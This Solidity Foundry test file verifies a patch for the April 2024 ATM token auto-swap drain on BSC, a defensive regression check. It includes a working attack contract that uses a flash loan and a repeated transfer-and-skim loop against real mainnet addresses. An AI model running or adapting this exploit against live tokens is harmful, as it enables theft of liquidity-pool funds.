// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the ATM token (BSC, Apr 2024) auto-swap drain.
//
// The fix (patch/fix.diff): the token keeps a counter of the ATM it collected as fees
// (`_feeTokensToSwap`, appended after the last state variable) and the auto-swap in
// `_transfer` sells at most that counter, instead of `balanceOf(address(this))`. The
// contract's ~8.8e29 ATM launch/airdrop inventory is no longer sold into the pair on
// every "sell". The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Token.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-ATM_exp --match-path test/ATM_patch.sol -vv

/// The DeFiHackLabs attack from test/ATM_exp.sol (inline on the test contract there),
/// moved into its own contract so it can run against both versions.
contract ATMAttacker {
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    Uni_Pair_V3 constant pool = Uni_Pair_V3(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
    Uni_Pair_V2 constant wbnb_atm = Uni_Pair_V2(0x1F5b26DCC6721c21b9c156Bf6eF68f51c0D075b7);
    Uni_Router_V2 constant router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant ATM = IERC20(0xa5957E0E2565dc93880da7be32AbCBdF55788888);
    uint256 borrow_amount;

    function run() external {
        borrow_amount = WBNB.balanceOf(address(pool)) - 1e18;
        pool.flash(address(this), 0, borrow_amount, "");
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes memory) public {
        uint256 i = 0;
        uint256 j = 0;
        swap_token_to_token(address(WBNB), address(USDT), WBNB.balanceOf(address(this)) - 170 ether);
        while (j < 2) {
            swap_token_to_token(address(WBNB), address(ATM), 70 ether);
            while (i < 100) {
                uint256 pair_wbnb = WBNB.balanceOf(address(wbnb_atm));
                ATM.transfer(address(wbnb_atm), ATM.balanceOf(address(this)));
                wbnb_atm.skim(address(this));
                (, uint256 wbnb_r,) = wbnb_atm.getReserves();
                uint256 pair_lost = (pair_wbnb - wbnb_r) / 1e18;
                if (pair_lost == 7) {
                    break;
                }
                i++;
            }
            j++;
        }
        i = 0;
        while (i < 15) {
            uint256 pair_wbnb = WBNB.balanceOf(address(wbnb_atm));
            ATM.transfer(address(wbnb_atm), ATM.balanceOf(address(this)));
            wbnb_atm.skim(address(this));
            (, uint256 wbnb_r,) = wbnb_atm.getReserves();
            uint256 pair_lost = (pair_wbnb - wbnb_r) / 1e18;
            if (pair_lost == 0) {
                break;
            }
            i++;
        }
        swap_token_to_token(address(ATM), address(WBNB), ATM.balanceOf(address(this)));
        swap_token_to_token(address(USDT), address(WBNB), USDT.balanceOf(address(this)));
        WBNB.transfer(address(pool), borrow_amount * 10_000 / 9975 + 1000);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(router), amount);
        address[] memory path = new address[](2);
        path[0] = address(a);
        path[1] = address(b);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract ATMPatchTest is Test {
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0x1F5b26DCC6721c21b9c156Bf6eF68f51c0D075b7);
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IERC20 constant ATM = IERC20(0xa5957E0E2565dc93880da7be32AbCBdF55788888);
    string constant PATCHED_RUNTIME = "patch/runtime/0xa5957e0e2565dc93880da7be32abcbdf55788888.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_483_300);
        vm.label(address(ATM), "ATM");
        vm.label(address(PAIR), "ATM/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(ATM), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the attack drain the pair (same attack, same fork block).
    function test_vulnerable_pairDrained() public {
        uint256 pairBefore = WBNB.balanceOf(address(PAIR));
        ATMAttacker attacker = new ATMAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(profit, 200 ether, "vulnerable token should let the attacker profit");
    }

    /// The patched token: the same attack fails and the pair keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairBefore = WBNB.balanceOf(address(PAIR));
        uint256 contractAtmBefore = ATM.balanceOf(address(ATM));
        ATMAttacker attacker = new ATMAttacker();
        vm.expectRevert();
        attacker.run();
        emit log_named_decimal_uint("patched: pair WBNB before", pairBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB.balanceOf(address(PAIR)), pairBefore, "pair keeps its WBNB");
        assertEq(ATM.balanceOf(address(ATM)), contractAtmBefore, "token inventory untouched");
    }

    /// The patch keeps the tax token working: a buy collects the 3% fee, and the next sell
    /// auto-swaps that fee (to the fund and USDT dividends) without touching the contract's
    /// launch inventory.
    function test_patched_sellSwapsOnlyCollectedFees() public {
        _applyPatch();
        address user = makeAddr("user");
        vm.deal(user, 10 ether);
        uint256 inventory = ATM.balanceOf(address(ATM));

        vm.startPrank(user);
        WBNB.deposit{value: 10 ether}();
        _swap(address(WBNB), address(ATM), 1 ether, user);
        uint256 bought = ATM.balanceOf(user);
        uint256 buyFee = ATM.balanceOf(address(ATM)) - inventory;
        assertGt(bought, 0, "user bought ATM");
        assertApproxEqAbs(buyFee, bought * 300 / 9700, 1, "3% buy fee kept by the token");

        uint256 pairAtmBefore = ATM.balanceOf(address(PAIR));
        uint256 wbnbBefore = WBNB.balanceOf(user);
        _swap(address(ATM), address(WBNB), bought, user);
        vm.stopPrank();

        uint256 got = WBNB.balanceOf(user) - wbnbBefore;
        uint256 sellFee = bought * 300 / 10000;
        emit log_named_decimal_uint("patched: user bought ATM", bought, 1);
        emit log_named_decimal_uint("patched: buy fee (ATM)", buyFee, 1);
        emit log_named_decimal_uint("patched: user sold for WBNB", got, 18);
        emit log_named_decimal_uint("patched: token ATM after sell", ATM.balanceOf(address(ATM)), 1);
        assertGt(got, 0.9 ether, "the sell pays out about what was bought (minus fees)");
        // The auto-swap sold the buy fee only: the contract keeps its inventory plus the sell fee
        // (the LP leg of the fee swap may leave a few ATM behind).
        assertGe(ATM.balanceOf(address(ATM)), inventory + sellFee, "inventory is not sold");
        assertLe(ATM.balanceOf(address(ATM)), inventory + sellFee + buyFee, "the collected buy fee was processed");
        assertLt(ATM.balanceOf(address(PAIR)) - pairAtmBefore, bought + buyFee, "only the user's ATM and the fee reach the pair");
    }

    function _swap(address a, address b, uint256 amount, address to) internal {
        IERC20(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, to, block.timestamp);
    }
}
